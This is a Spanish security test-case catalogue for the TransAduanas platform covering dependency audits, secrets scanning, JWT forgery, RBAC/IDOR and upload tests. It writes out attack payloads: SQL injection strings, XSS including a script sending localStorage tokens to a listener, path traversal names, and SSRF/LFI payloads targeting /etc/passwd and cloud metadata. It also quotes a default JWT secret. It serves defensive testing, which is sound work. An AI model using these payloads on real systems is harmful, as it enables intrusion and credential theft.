# Catálogo de Casos de Prueba de Seguridad (`SEG-01` a `SEG-12`) — TransAduanas

Especificación técnica detallada de los **12 escenarios de prueba de seguridad** de la plataforma **TransAduanas**. Cada ficha define fase, riesgo OWASP, activos exactos del repositorio, herramientas, payloads/procedimiento, criterios objetivos de aceptación y mitigación recomendada.

> Consulta el [Plan Maestro de Pruebas de Seguridad](README.md) para la visión global por fases (S1–S6) y el [Manual de Ejecución](MANUAL-EJECUCION.md) para lanzar los scripts de [`utilities/seguridad/`](../../utilities/seguridad/).

---

## SEG-01 — Auditoría SCA de Dependencias Maven, npm e Imágenes Docker

| Campo | Detalle |
| :--- | :--- |
| **ID y Nombre** | **SEG-01** — Análisis de Composición de Software (SCA) Backend, Frontend y Contenedores |
| **Fase y Severidad Potencial** | **S1 / S2** · Severidad potencial: **Alta / Crítica** |
| **Objetivo y Riesgo OWASP** | Identificar dependencias con vulnerabilidades conocidas (CVEs) y paquetes obsoletos en Java/Maven, Node/npm e imágenes base Docker. <br>**OWASP:** `A06:2021 — Vulnerable and Outdated Components` · `API9:2023`. |
| **Activos / Archivos Evaluados** | - [`backend-sga/pom.xml`](../../backend-sga/pom.xml) (`spring-boot-starter-parent 4.1.2`, `jjwt 0.13.0`, `openhtmltopdf-pdfbox 1.0.10`, `mysql-connector-j`)<br>- [`app-sga/package.json`](../../app-sga/package.json), [`app-b2b/package.json`](../../app-b2b/package.json), [`app-landing/package.json`](../../app-landing/package.json)<br>- [`docker-compose.yml`](../../docker-compose.yml) y Dockerfiles de `sga-backend`, `app-sga`, `app-b2b`, `app-landing` |
| **Precondiciones y Herramientas** | Java 21 / `./mvnw`, Node.js + `npm`. <br>**Script:** [`seg01_dependencias_sca.sh`](../../utilities/seguridad/seg01_dependencias_sca.sh) · **Externas:** `mvnw dependency:tree`, `npm audit`, `trivy` (fs/image), `snyk` (opcional). |
| **Procedimiento / Payloads** | 1. Generar árbol de dependencias Java (`./mvnw dependency:tree`) y detectar versiones sin fijar o librerías con historial de riesgo (`openhtmltopdf`, Jackson, Tomcat embebido).<br>2. Ejecutar `npm audit --json` en `app-sga/`, `app-b2b/` y `app-landing/` para verificar `axios`, `vue`, `primevue`, `vite`.<br>3. Si `trivy` está disponible, ejecutar `trivy fs . --severity HIGH,CRITICAL` y `trivy image` sobre las imágenes construidas.<br>4. Consolidar hallazgos por severidad (`CRITICAL`, `HIGH`, `MODERATE`). |
| **Criterio de Aceptación** | **Seguro:** `0` vulnerabilidades `CRITICAL` o `HIGH` explotables sin mitigación en dependencias productivas y lockfiles actualizados.<br>**Vulnerable:** Presencia de CVEs `CRITICAL`/`HIGH` con *fix* disponible en `pom.xml`, `package-lock.json` o imágenes base sin actualizar. |
| **Mitigación Recomendada** | Fijar versiones seguras y habilitar parches periódicos en `pom.xml` y `package-lock.json`; incorporar `trivy fs` / `trivy image` en [`.github/workflows/docker-publish.yml`](../../.github/workflows/docker-publish.yml) bloqueando publicaciones con CVEs críticos. |

---

## SEG-02 — Detección de Secretos en Repositorio/Git y Configuraciones Inseguras

| Campo | Detalle |
| :--- | :--- |
| **ID y Nombre** | **SEG-02** — Escaneo de Secretos Hardcodeados y Endurecimiento de Configuración |
| **Fase y Severidad Potencial** | **S2** · Severidad potencial: **Crítica** |
| **Objetivo y Riesgo OWASP** | Detectar llaves JWT, contraseñas de BD, tokens API o configuraciones inseguras expuestas en archivos fuente, Compose o historial Git. <br>**OWASP:** `A02:2021 — Cryptographic Failures` · `A05:2021 — Security Misconfiguration`. |
| **Activos / Archivos Evaluados** | - [`backend-sga/src/main/resources/application.properties`](../../backend-sga/src/main/resources/application.properties) (`jwt.secret`, `JPA_SHOW_SQL`, `allowPublicKeyRetrieval=true`)<br>- [`backend-sga/src/main/resources/application-staging.properties`](../../backend-sga/src/main/resources/application-staging.properties) y [`application-monitoreo.properties`](../../backend-sga/src/main/resources/application-monitoreo.properties)<br>- [`docker-compose.yml`](../../docker-compose.yml) y [`docker-compose.monitoreo.yml`](../../docker-compose.monitoreo.yml) (`GF_AUTH_ANONYMOUS_ENABLED`, `alloy` `user: "0:0"`, `docker.sock`)<br>- Historial Git completo del repositorio |
| **Precondiciones y Herramientas** | Acceso de lectura al repositorio local. <br>**Script:** [`seg02_secretos_y_config.py`](../../utilities/seguridad/seg02_secretos_y_config.py) · **Externas:** `gitleaks`, `trufflehog` (opcionales). |
| **Procedimiento / Payloads** | 1. Analizar archivos `.properties`, `.yml`, `.env*`, `.js`, `.java` buscando patrones de secretos (`jwt.secret=...`, `password=`, llaves privadas PEM, tokens Bearer/GHCR).<br>2. Verificar en `application.properties` valores por defecto peligrosos: `jwt.secret` predecible (`sga_platform_secret_key_super_segura_2026_jwt_token_auth`), `JPA_SHOW_SQL:true`, `ddl-auto:update`, `useSSL=false` + `allowPublicKeyRetrieval=true`.<br>3. Revisar `docker-compose.monitoreo.yml`: acceso anónimo a Grafana y montaje de `/var/run/docker.sock` con usuario `0:0` en `sga-alloy`.<br>4. Ejecutar `gitleaks detect --source . --no-banner` o `trufflehog git file://.` si están instalados. |
| **Criterio de Aceptación** | **Seguro:** Ningún secreto productivo en el repositorio; `jwt.secret` obligatorio sin fallback en producción; `show-sql=false`, `ddl-auto=validate`, Grafana sin acceso anónimo en despliegues expuestos.<br>**Vulnerable:** Secretos reutilizables en código o historial Git, fallback de `jwt.secret` activo en producción (permite forjar cualquier token JWT) o contenedores con acceso privilegiado innecesario. |
| **Mitigación Recomendada** | Eliminar el valor por defecto de `jwt.secret` en `application.properties` (exigir variable de entorno como en `docker-compose.yml`), desactivar `GF_AUTH_ANONYMOUS_ENABLED` fuera de entornos efímeros, usar TLS en MySQL para producción y ejecutar `gitleaks` en pre-commit/CI. |

---

## SEG-03 — Reconocimiento de Puertos y Servicios Docker/Nginx

| Campo | Detalle |
| :--- | :--- |
| **ID y Nombre** | **SEG-03** — Mapeo de Superficie de Red, Puertos Expuestos y Fingerprinting |
| **Fase y Severidad Potencial** | **S2** · Severidad potencial: **Media / Alta** |
| **Objetivo y Riesgo OWASP** | Inventariar puertos TCP accesibles desde el host/red y detectar servicios administrativos o banners innecesariamente expuestos. <br>**OWASP:** `A05:2021 — Security Misconfiguration` · `API9:2023 — Improper Inventory Management`. |
| **Activos / Archivos Evaluados** | - Puertos definidos en [`docker-compose.yml`](../../docker-compose.yml): `3306` (MySQL), `5173` (`app-landing`), `5174` (`app-b2b`), `5180` (`app-sga`), `8085` (`sga-backend`)<br>- Puertos en [`docker-compose.monitoreo.yml`](../../docker-compose.monitoreo.yml): `9090` (Prometheus), `3000` (Grafana), `9086` (Actuator interno), `12345` (Alloy) |
| **Precondiciones y Herramientas** | Stack Docker o servicios locales activos. <br>**Script:** [`seg03_reconocimiento_puertos.sh`](../../utilities/seguridad/seg03_reconocimiento_puertos.sh) · **Externas:** `nmap`, `nikto`, `ss`/`curl`. |
| **Procedimiento / Payloads** | 1. Sondear los puertos objetivo (`3306, 5173, 5174, 5180, 8085, 9086, 9090, 3000`) con `nmap -sV -sC` (o verificación TCP nativa si `nmap` no está instalado).<br>2. Confirmar que `3306` y `8085` no queden ligados a `0.0.0.0` en producción (solo Nginx debe proxyear `/api/`), y que `9086` no sea accesible desde fuera de la red Docker.<br>3. Ejecutar `nikto` sobre `http://localhost:5180`, `http://localhost:5174` y `http://localhost:8085` para identificar rutas por defecto, divulgación de versión (`Server: nginx/...`) y métodos HTTP permitidos (`TRACE`/`OPTIONS`). |
| **Criterio de Aceptación** | **Seguro:** Solo puertos web previstos accesibles externamente; `9086` (Actuator) y `3306` (MySQL) restringidos a red interna/`127.0.0.1`; sin banners de versión ni rutas administrativas expuestas.<br>**Vulnerable:** MySQL (`3306`), Actuator (`9086`) o API directa (`8085`) expuestos en `0.0.0.0` en despliegue productivo, o divulgación de versiones exactas en cabecera `Server`. |
| **Mitigación Recomendada** | En producción, vincular puertos de soporte a `127.0.0.1` o mantenerlos solo en red interna Docker (`expose` en lugar de `ports`), añadir `server_tokens off;` en los 3 `nginx.conf` y publicar únicamente un reverse proxy TLS (`443`). |

---

## SEG-04 — Cabeceras HTTP de Seguridad en Nginx/API y Validación CORS

| Campo | Detalle |
| :--- | :--- |
| **ID y Nombre** | **SEG-04** — Auditoría de Cabeceras de Seguridad HTTP y Política CORS |
| **Fase y Severidad Potencial** | **S2 / S3** · Severidad potencial: **Media** |
| **Objetivo y Riesgo OWASP** | Verificar presencia de defensas del navegador (*Clickjacking*, *MIME sniffing*, XSS/CSP, HSTS) y validar que CORS no permita orígenes arbitrarios ni refleje `Origin` malicioso con credenciales. <br>**OWASP:** `A05:2021 — Security Misconfiguration` · `API8:2023 — Security Misconfiguration`. |
| **Activos / Archivos Evaluados** | - [`app-sga/nginx.conf`](../../app-sga/nginx.conf) (`:5180`), [`app-b2b/nginx.conf`](../../app-b2b/nginx.conf) (`:5174`), [`app-landing/nginx.conf`](../../app-landing/nginx.conf) (`:5173`)<br>- [`CorsConfig.java`](../../backend-sga/src/main/java/pe/sga/config/CorsConfig.java) (`allowCredentials(true)`, `allowedOriginPatterns`) |
| **Precondiciones y Herramientas** | Stack levantado (`8085`, `5180`, `5174`, `5173`) o revisión estática previa. <br>**Script:** [`seg04_cabeceras_y_cors.py`](../../utilities/seguridad/seg04_cabeceras_y_cors.py) · **Externas:** `curl -I`. |
| **Procedimiento / Payloads** | 1. Inspeccionar respuestas `GET` en `:5180`, `:5174`, `:5173` y `:8085/api/v1/health` verificando: `X-Frame-Options`, `X-Content-Type-Options: nosniff`, `Content-Security-Policy`, `Referrer-Policy`, `Permissions-Policy` y ausencia de `Server: nginx/x.y.z`.<br>2. Enviar peticiones `OPTIONS` y `GET` hacia `/api/v1/catalogos/puertos` y `/api/v1/auth/me` con `Origin: https://evil.attacker.pe`, `Origin: null` y `Origin: http://localhost:5180.evil.pe`.<br>3. Comprobar que nunca se devuelva `Access-Control-Allow-Origin: https://evil.attacker.pe` ni `*` combinado con `Access-Control-Allow-Credentials: true`. |
| **Criterio de Aceptación** | **Seguro:** Todas las SPAs y API devuelven `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY/SAMEORIGIN`, `Content-Security-Policy` restrictiva y `Referrer-Policy`; CORS rechaza orígenes externos y `null`.<br>**Vulnerable:** Ausencia de cabeceras de seguridad en `nginx.conf` (estado inicial observado en los 3 Nginx) o reflexión de `Origin` no autorizado con `Access-Control-Allow-Credentials: true`. |
| **Mitigación Recomendada** | Incorporar bloque estándar `add_header` en `app-sga/nginx.conf`, `app-b2b/nginx.conf` y `app-landing/nginx.conf` (con `server_tokens off;`) y mantener `CORS_ALLOWED_ORIGINS` con lista exacta de orígenes HTTPS en producción sin comodines `*`. |

---

## SEG-05 — Validación JWT, Fuerza Bruta en Login y Exposición de Actuator

| Campo | Detalle |
| :--- | :--- |
| **ID y Nombre** | **SEG-05** — Robustez de Autenticación JWT, Brute-Force y Endpoints de Gestión |
| **Fase y Severidad Potencial** | **S3 / S4** · Severidad potencial: **Alta / Crítica** |
| **Objetivo y Riesgo OWASP** | Comprobar rechazo de tokens manipulados, resistencia ante fuerza bruta de credenciales en login interno/portal y aislamiento efectivo de `/actuator/**`. <br>**OWASP:** `A07:2021 — Identification and Authentication Failures` · `API2:2023 — Broken Authentication`. |
| **Activos / Archivos Evaluados** | - `POST /api/v1/auth/login` ([`AuthController.java`](../../backend-sga/src/main/java/pe/sga/controller/AuthController.java))<br>- `POST /api/v1/portal/auth/login` ([`PortalController.java`](../../backend-sga/src/main/java/pe/sga/controller/PortalController.java))<br>- [`JwtTokenProvider.java`](../../backend-sga/src/main/java/pe/sga/config/JwtTokenProvider.java) y [`JwtAuthenticationFilter.java`](../../backend-sga/src/main/java/pe/sga/config/JwtAuthenticationFilter.java)<br>- [`MonitoringSecurityConfig.java`](../../backend-sga/src/main/java/pe/sga/config/MonitoringSecurityConfig.java) (`/actuator/health`, `/actuator/prometheus`, `/actuator/env`) |
| **Precondiciones y Herramientas** | Backend activo (`8085`), opcional perfil `monitoreo` (`9086`). <br>**Script:** [`seg05_jwt_y_autenticacion.py`](../../utilities/seguridad/seg05_jwt_y_autenticacion.py) · **Externas:** Burp Suite Repeater/Intruder, `jwt_tool`. |
| **Procedimiento / Payloads** | 1. **Manipulación JWT:** Enviar a `GET /api/v1/auth/me` y `GET /api/v1/portal/perfil`: (a) token con `"alg":"none"` sin firma, (b) token con firma corrupta (último byte alterado), (c) token firmado con el secreto fallback por defecto de `application.properties`, (d) token expirado, (e) token de `CLIENTE_PORTAL` contra `/api/v1/auth/me` y viceversa.<br>2. **Fuerza bruta controlada:** Enviar 20 intentos fallidos consecutivos contra `POST /api/v1/auth/login` (`admin`) y `POST /api/v1/portal/auth/login` (`20370146994`) verificando si existe bloqueo temporal (`429`/`423`) o si responde `401` ilimitadamente.<br>3. **Actuator:** Consultar `/actuator`, `/actuator/env`, `/actuator/heapdump`, `/actuator/mappings`, `/actuator/prometheus` en puerto `8085` (debe denegar) y en `9086` si está expuesto. |
| **Criterio de Aceptación** | **Seguro:** Tokens `alg=none`, alterados o expirados reciben `401`; el backend en `8085` NO usa el secreto fallback en producción; existe *rate limiting* o bloqueo ante fuerza bruta; `/actuator/env` y `/actuator/heapdump` inaccesibles en `8085` y `9086`.<br>**Vulnerable:** Aceptación de token firmado con secreto por defecto, ausencia de *rate limiting* en login (permite diccionario ilimitado) o exposición de `/actuator/prometheus`/`/env` en `8085`. |
| **Mitigación Recomendada** | Implementar *rate limiting* (Bucket4j / Nginx `limit_req_zone`) y bloqueo progresivo tras N intentos fallidos en ambos endpoints de login; rotar `JWT_SECRET` con ≥ 32 bytes aleatorios criptográficos y migrar el token del SPA desde `localStorage` a cookie `HttpOnly; Secure; SameSite=Strict`. |

---

## SEG-06 — Matriz RBAC (7 Actores) y Aislamiento Horizontal IDOR/BOLA B2B

| Campo | Detalle |
| :--- | :--- |
| **ID y Nombre** | **SEG-06** — Control de Acceso Vertical (RBAC) y Horizontal Multi-Tenant (IDOR/BOLA) |
| **Fase y Severidad Potencial** | **S4** · Severidad potencial: **Crítica** |
| **Objetivo y Riesgo OWASP** | Garantizar que ninguno de los 7 roles pueda invocar operaciones fuera de [`SecurityRoles.java`](../../backend-sga/src/main/java/pe/sga/config/SecurityRoles.java) ni acceder o modificar recursos de otro cliente B2B cambiando IDs en rutas/parámetros. <br>**OWASP:** `A01:2021 — Broken Access Control` · `API1:2023 — Broken Object Level Authorization (BOLA)` · `API5:2023 — Broken Function Level Authorization`. |
| **Activos / Archivos Evaluados** | - [`SecurityRoles.java`](../../backend-sga/src/main/java/pe/sga/config/SecurityRoles.java)<br>- Endpoints internos: `/api/v1/admin/auditoria/**`, `/api/v1/admin/sistema/**`, `/api/v1/usuarios/**`, `/api/v1/finanzas/liquidaciones/**`, `/api/v1/almacen/**`, `/api/v1/cotizaciones/**`, `/api/v1/expedientes/**`<br>- Endpoints B2B: `/api/v1/portal/cotizaciones/{id}`, `/api/v1/portal/cotizaciones/{id}/pdf`, `/api/v1/portal/expedientes/{id}`, `/api/v1/portal/expedientes/{id}/tracking`, `/api/v1/documentos/{id}`, `/api/v1/documentos/{id}/descargar` |
| **Precondiciones y Herramientas** | Base inicializada con [`db/seed.sql`](../../db/seed.sql) (los 7 roles + clientes `20370146994` Camposol y `20440058771` Danper). <br>**Script:** [`seg06_rbac_y_idor.py`](../../utilities/seguridad/seg06_rbac_y_idor.py) · **Externas:** Burp Suite Repeater + extensión Autorize. |
| **Procedimiento / Payloads** | 1. **Matriz RBAC (7 actores):** Autenticar `admin`, `gerente`, `comercial`, `supervisor`, `agente`, `contador` y `20370146994`; probar acceso cruzado a auditoría TI (`GET /api/v1/admin/auditoria`), gestión de usuarios (`POST /api/v1/usuarios`), liquidaciones (`GET /api/v1/finanzas/liquidaciones`), almacén (`GET /api/v1/almacen`) y creación de catálogos (`POST /api/v1/catalogos/puertos`).<br>2. **IDOR/BOLA Horizontal B2B:** Autenticado como `20370146994` (Camposol), listar sus IDs propios y enumerar secuencialmente IDs pertenecientes a `20440058771` (Danper) o `20511894520` (LG) en `/api/v1/portal/cotizaciones/{id}`, `/api/v1/portal/expedientes/{id}`, `/api/v1/documentos?idCliente=<otro>` y `/api/v1/documentos/{id}/descargar`. |
| **Criterio de Aceptación** | **Seguro:** Cada intento fuera de rol o sobre entidad ajena devuelve `403 Forbidden` (o `404 Not Found` sin fuga de metadatos); `0` registros ajenos expuestos.<br>**Vulnerable:** Cualquier respuesta `200 OK` devolviendo cotizaciones, expedientes, facturas o documentos de otro RUC, o ejecución administrativa por un rol operativo/comercial. |
| **Mitigación Recomendada** | Mantener verificación de propiedad (`idClienteAutenticado`) en capa servicio para toda consulta por ID y revisar que ningún endpoint omita `@PreAuthorize` o validación comercial por agente. |

---

## SEG-07 — Subida Maliciosa de Archivos, XSS vía SVG/Preview y Path Traversal

| Campo | Detalle |
| :--- | :--- |
| **ID y Nombre** | **SEG-07** — Seguridad en Carga Multipart, Almacenamiento y Previsualización de Documentos |
| **Fase y Severidad Potencial** | **S4** · Severidad potencial: **Alta** |
| **Objetivo y Riesgo OWASP** | Evaluar validación de extensiones/MIME/magic bytes en subida de adjuntos, prevenir *Stored XSS* en `/preview` (`Content-Disposition: inline`) y validar resistencia frente a *Path Traversal*. <br>**OWASP:** `A03:2021 — Injection (XSS)` · `A04:2021 — Insecure Design` · `A01:2021 — Path Traversal`. |
| **Activos / Archivos Evaluados** | - [`DocumentoController.java`](../../backend-sga/src/main/java/pe/sga/controller/DocumentoController.java) (`POST /api/v1/documentos/upload`, `GET /api/v1/documentos/{id}/preview`, `GET /api/v1/documentos/{id}/descargar`)<br>- [`DocumentoServiceImpl.java`](../../backend-sga/src/main/java/pe/sga/service/impl/DocumentoServiceImpl.java) y [`LocalStorageServiceImpl.java`](../../backend-sga/src/main/java/pe/sga/service/impl/LocalStorageServiceImpl.java)<br>- También rutas de subida en [`PortalController.java`](../../backend-sga/src/main/java/pe/sga/controller/PortalController.java) (vouchers/documentos) |
| **Precondiciones y Herramientas** | Token válido (interno o `CLIENTE_PORTAL` con entidad propia). <br>**Script:** [`seg07_upload_y_preview.py`](../../utilities/seguridad/seg07_upload_y_preview.py) · **Externas:** Burp Suite Repeater. |
| **Procedimiento / Payloads** | 1. **Path Traversal en `filename`:** Subir multipart con `filename="../../evil.txt"`, `filename="..\\..\\evil.jsp"`, y nombres con null-byte (`doc.pdf%00.html`).<br>2. **Stored XSS vía SVG/HTML en `/preview`:** Subir archivo `xss.svg` con payload `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)">` (`Content-Type: image/svg+xml`) o `xss.html` (`text/html`), y consultar `GET /api/v1/documentos/{id}/preview`.<br>3. **Spoofing de Magic Bytes / Ejecutables:** Subir binario ELF/PE o script `.sh`/`.jsp` renombrado a `.pdf` o con `Content-Type: application/pdf`.<br>4. **Poliglota / Zip Bomb / Límites:** Probar archivo vacío y archivo superior a `25MB` para verificar respuesta controlada (`400`/`413`) sin `500`. |
| **Criterio de Aceptación** | **Seguro:** Nombres con `..` rechazados con `400` y archivos almacenados con UUID fuera de webroot; extensiones ejecutables/HTML/SVG bloqueadas o servidas con `Content-Disposition: attachment` + `Content-Security-Policy: sandbox` + `X-Content-Type-Options: nosniff`; magic bytes validados frente a la lista blanca (`PDF`, `PNG`, `JPEG`, `XLSX`, `DOCX`).<br>**Vulnerable:** `/preview` responde `200 OK` con `Content-Type: image/svg+xml` o `text/html` e `inline` sin `CSP: sandbox` (ejecuta JS en el origen de la app y roba `localStorage.sga_token`), o permite subir `.exe`/`.sh`/`.html` falsificando MIME. |
| **Mitigación Recomendada** | En [`DocumentoServiceImpl.java`](../../backend-sga/src/main/java/pe/sga/service/impl/DocumentoServiceImpl.java), validar lista blanca de extensiones + detección de *magic bytes* reales (Apache Tika o firmas de cabecera) ignorando `file.getContentType()` del cliente; en `DocumentoController.previsualizar()`, restringir `inline` solo a `application/pdf`, `image/png` e `image/jpeg` y añadir `Content-Security-Policy: default-src 'none'; sandbox` + `X-Content-Type-Options: nosniff`. |

---

## SEG-08 — Inyecciones SQLi, XSS Almacenado y HTML/SSRF en OpenHTMLtoPDF

| Campo | Detalle |
| :--- | :--- |
| **ID y Nombre** | **SEG-08** — Pruebas de Inyección SQL, XSS Almacenado y Renderizado HTML→PDF |
| **Fase y Severidad Potencial** | **S4** · Severidad potencial: **Alta / Crítica** |
| **Objetivo y Riesgo OWASP** | Verificar parametrización efectiva de consultas SQL/JPQL, neutralización de XSS en entradas persistidas y prevención de inyección HTML/SSRF/LFI en los reportes PDF generados con `openhtmltopdf`. <br>**OWASP:** `A03:2021 — Injection` · `A10:2021 — Server-Side Request Forgery (SSRF)`. |
| **Activos / Archivos Evaluados** | - Filtros y búsquedas en `/api/v1/clientes`, `/api/v1/cotizaciones`, `/api/v1/expedientes`, `/api/v1/admin/auditoria`<br>- [`ReporteJasperServiceImpl.java`](../../backend-sga/src/main/java/pe/sga/service/impl/ReporteJasperServiceImpl.java) (`PdfRendererBuilder`, `templateEngine.process`, `sanitizeXmlText`)<br>- Endpoints de exportación PDF: `/api/v1/cotizaciones/{id}/pdf`, `/api/v1/portal/cotizaciones/{id}/pdf`, `/api/v1/admin/auditoria/exportar-pdf` |
| **Precondiciones y Herramientas** | Entorno activo con cuenta `AGENTE_COMERCIAL` / `ADMINISTRADOR_TI` / `CLIENTE_PORTAL`. <br>**Script:** [`seg08_inyecciones_sqli_xss_pdf.py`](../../utilities/seguridad/seg08_inyecciones_sqli_xss_pdf.py) · **Externas:** `sqlmap`, Burp Suite Repeater. |
| **Procedimiento / Payloads** | 1. **SQLi:** Enviar payloads `' OR '1'='1`, `1' UNION SELECT NULL-- -`, `1' AND SLEEP(3)-- -` en parámetros `query`/`buscar`/`estado`/`operacion` de clientes, cotizaciones y auditoría.<br>2. **XSS Almacenado:** Registrar prospecto o solicitud de cotización con `<img src=x onerror=alert(1)>` y `<script>fetch('http://127.0.0.1:9999/?t='+localStorage.sga_token)</script>` en razón social/observaciones y comprobar que la API y las vistas Vue escapen la salida.<br>3. **HTML/SSRF Injection en `openhtmltopdf`:** Insertar `<iframe src="file:///etc/passwd">`, `<img src="http://127.0.0.1:9086/actuator/prometheus">` y `<link rel="stylesheet" href="http://169.254.169.254/latest/meta-data/">` en campos reflejados en la cotización/informe y solicitar la generación del PDF (`%PDF-`), verificando si el servidor realiza peticiones salientes o incluye contenido externo. |
| **Criterio de Aceptación** | **Seguro:** Cero errores SQL/JDBC ni retardos por `SLEEP`; payloads XSS renderizados como texto plano (escape Thymeleaf `th:text` y Vue `{{ }}`); `PdfRendererBuilder` bloquea resoluciones `http://`/`file://` externas mediante `useUriResolver` restrictivo.<br>**Vulnerable:** Error de sintaxis SQL (`500` con `SQLSyntaxErrorException`), ejecución JS en SPA, o petición HTTP/acceso a archivo local originada desde `sga-backend` al generar el PDF. |
| **Mitigación Recomendada** | Configurar `FSUriResolver` personalizado en `PdfRendererBuilder` que rechace esquemas `file://`, `http://` y `https://` externos (permitiendo solo recursos estáticos locales empaquetados), validar `th:text` (nunca `th:utext`) en todas las plantillas Thymeleaf de `resources/templates/reports/` y mantener consultas JPA parametrizadas. |

---

## SEG-09 — Fuzzing de Endpoints `/api/v1/**` y Detección de Errores `500`

| Campo | Detalle |
| :--- | :--- |
| **ID y Nombre** | **SEG-09** — Fuzzing de Rutas, Verbos HTTP, Parámetros Límite y Manejo de Excepciones |
| **Fase y Severidad Potencial** | **S5** · Severidad potencial: **Media** |
| **Objetivo y Riesgo OWASP** | Descubrir rutas ocultas o heredadas sin protección, verbos HTTP inesperados y entradas malformadas que provoquen excepciones `500 Internal Server Error` o fuga de *stack traces*. <br>**OWASP:** `A05:2021 — Security Misconfiguration` · `API9:2023 — Improper Inventory Management`. |
| **Activos / Archivos Evaluados** | - Todos los endpoints bajo `/api/v1/**` en `sga-backend:8085` y proxys Nginx (`:5180/api/`, `:5174/api/`) |
| **Precondiciones y Herramientas** | Backend activo (`8085`). <br>**Script:** [`seg09_fuzzing_endpoints.py`](../../utilities/seguridad/seg09_fuzzing_endpoints.py) · **Externas:** `ffuf`, `wfuzz`. |
| **Procedimiento / Payloads** | 1. Fuzzing de diccionario de rutas administrativas/debug (`/swagger-ui.html`, `/v3/api-docs`, `/h2-console`, `/api/v1/debug`, `/actuator/env`, `/.git/HEAD`, `/api/v1/backup`).<br>2. Fuzzing de parámetros sobre endpoints válidos con valores extremos: IDs negativos (`-1`), `2147483648` (overflow `Integer`), cadenas Unicode/null-bytes, JSON malformado (`{` o tipos invertidos `{"idCliente":"abc"}`), y Content-Type inesperado (`text/xml`).<br>3. Verificar que ninguna respuesta contenga `java.lang.`, `org.springframework.`, `SQLException` ni código HTTP `500` no controlado. |
| **Criterio de Aceptación** | **Seguro:** Rutas administrativas/debug inexistentes o bloqueadas (`401`/`403`/`404`); entradas malformadas devuelven `400 Bad Request` uniforme (`ApiResponseDTO`) sin stack traces ni respuestas `500`.<br>**Vulnerable:** Presencia de `/swagger-ui` o `/h2-console` accesibles, respuestas `500` frecuentes por falta de `@Valid`/manejo en `GlobalExceptionHandler`, o filtración de rutas/clases Java en mensajes de error. |
| **Mitigación Recomendada** | Asegurar captura integral en `GlobalExceptionHandler` (`MethodArgumentTypeMismatchException`, `HttpMessageNotReadableException`, `MaxUploadSizeExceededException`) devolviendo mensajes genéricos y código `400`/`413`. |

---

## SEG-10 — Pruebas de Carga bajo Ataque, DoS Moderado y Rate Limiting

| Campo | Detalle |
| :--- | :--- |
| **ID y Nombre** | **SEG-10** — Resiliencia ante Ráfagas Concurrentes, Agotamiento de Recursos y Rate Limiting |
| **Fase y Severidad Potencial** | **S5** · Severidad potencial: **Media / Alta** |
| **Objetivo y Riesgo OWASP** | Medir comportamiento del backend y base de datos ante tráfico concurrente anómalo (ráfagas de login BCrypt, listados pesados y generación repetida de PDFs con `openhtmltopdf`) observando métricas en Prometheus/Grafana. <br>**OWASP:** `A04:2021 — Insecure Design` · `API4:2023 — Unrestricted Resource Consumption`. |
| **Activos / Archivos Evaluados** | - `POST /api/v1/auth/login` (alto costo CPU por `BCryptPasswordEncoder`)<br>- `GET /api/v1/catalogos/puertos`, `GET /api/v1/cotizaciones/{id}/pdf`<br>- Observabilidad: `sga-prometheus` (`:9090`), `sga-grafana` (`:3000`), `/actuator/prometheus` (`:9086`) |
| **Precondiciones y Herramientas** | Stack con [`docker-compose.monitoreo.yml`](../../docker-compose.monitoreo.yml) recomendado. <br>**Script:** [`seg10_carga_resiliencia.py`](../../utilities/seguridad/seg10_carga_resiliencia.py) + Plan JMeter [`transaduanas_seguridad_dos.jmx`](../../utilities/seguridad/jmeter/transaduanas_seguridad_dos.jmx) · **Externas:** Apache JMeter (`jmeter`), Prometheus/Grafana. |
| **Procedimiento / Payloads** | 1. Ejecutar ráfagas controladas (ej. `20–50` hilos simultáneos durante `30–60 s`) contra login fallido, lectura pública de catálogos y generación de PDFs.<br>2. Registrar latencia p95/p99, tasa de errores `5xx`, saturación de pool HikariCP/Tomcat y presencia o ausencia de respuestas `429 Too Many Requests`.<br>3. Correlacionar picos de CPU/Heap JVM en Grafana (`http://127.0.0.1:3000`). |
| **Criterio de Aceptación** | **Seguro:** `0%` de caídas del contenedor (`OOMKilled`) y recuperación inmediata tras la ráfaga; idealmente activación de *rate limiting* (`429`) en login y generación de PDFs; `< 1%` errores `5xx` bajo carga moderada.<br>**Vulnerable:** Degradación persistente, agotamiento de conexiones MySQL/heap JVM ante 30 usuarios concurrentes generando PDFs, o ausencia total de `429` en endpoints costosos. |
| **Mitigación Recomendada** | Aplicar `limit_req_zone` en Nginx sobre `/api/v1/auth/` y `/pdf`, limitar tamaño de página en listados (`Pageable`), ajustar límites de memoria JVM (`-XX:MaxRAMPercentage`) y configurar alertas en Prometheus según [Guía de Monitoreo](../monitoreo.md). |

---

## SEG-11 — Escaneo Automatizado OWASP ZAP con Contexto JWT Autenticado

| Campo | Detalle |
| :--- | :--- |
| **ID y Nombre** | **SEG-11** — Escaneo DAST Integral sobre SPAs (`app-sga`, `app-b2b`) y API `/api/v1/**` |
| **Fase y Severidad Potencial** | **S3** · Severidad potencial: **Media / Alta** |
| **Objetivo y Riesgo OWASP** | Detectar automáticamente vulnerabilidades web y de API (XSS reflejado, cabeceras faltantes, cookies inseguras, fugas de información, *traversal* básico) cubriendo rutas protegidas mediante JWT. <br>**OWASP:** `OWASP Top 10 (2021)` · `OWASP API Security Top 10 (2023)`. |
| **Activos / Archivos Evaluados** | - `http://localhost:5180` (`app-sga`)<br>- `http://localhost:5174` (`app-b2b`)<br>- `http://localhost:8085/api/v1` (`sga-backend`) |
| **Precondiciones y Herramientas** | Stack levantado + Docker con imagen `ghcr.io/zaproxy/zaproxy:stable` (o instalación local de ZAP). <br>**Script:** [`seg11_owasp_zap_scan.sh`](../../utilities/seguridad/seg11_owasp_zap_scan.sh) · **Externas:** OWASP ZAP. |
| **Procedimiento / Payloads** | 1. Obtener un JWT válido desde `/api/v1/auth/login` (y opcionalmente B2B `/api/v1/portal/auth/login`).<br>2. Inyectar cabecera `Authorization: Bearer <token>` vía `-config replacer.full_list(0)...` en ZAP.<br>3. Ejecutar `zap-baseline.py` sobre `:5180` y `:5174`, y escaneo dirigido contra URLs semilla de `/api/v1/**`.<br>4. Exportar reportes HTML/JSON/Markdown en `utilities/seguridad/reportes/` y realizar triaje de falsos positivos (ej. fallback SPA `index.html`). |
| **Criterio de Aceptación** | **Seguro:** `0` alertas `High`/`Critical` confirmadas tras triaje; alertas `Medium` planificadas con mitigación documentada.<br>**Vulnerable:** Alertas `High` confirmadas (XSS, SQLi, exposición de archivos sensibles o tokens filtrados). |
